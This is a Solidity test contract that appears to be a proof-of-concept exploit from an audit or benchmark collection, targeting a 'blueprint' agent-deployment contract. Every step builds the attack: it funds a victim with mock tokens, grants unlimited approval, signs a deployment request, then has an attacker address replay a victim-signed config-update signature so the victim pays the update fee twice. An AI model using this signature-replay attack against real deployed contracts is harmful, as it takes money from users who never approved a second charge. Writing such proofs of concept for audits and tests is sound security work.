// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_102_L11_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant WORKER = address(0x1234567);
    address constant ATTACKER = address(0xBAD);

    address victim;
    bytes32 projId = bytes32(uint256(0x1234));
    bytes32 requestID;
    string constant PROPOSAL = "proposal";
    string constant SERVER = "https://server";
    string constant UPDATED = "updated-config";
    string constant UPDATE_SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments();
        _fundVictim();
        _createAgent();
        _pickup();
        _directUpdate();
        _replayWithSig();

        assertEq(mockToken.balanceOf(victim), 800e18, "victim was not charged twice");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createAgentWithTokenWithSig(
            projId, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
    }

    function _pickup() private {
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(projId, requestID);
    }

    function _directUpdate() private {
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), projId, requestID, UPDATED);
    }

    function _replayWithSig() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, UPDATED, UPDATE_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, requestID, UPDATED, sig
        );
    }
}
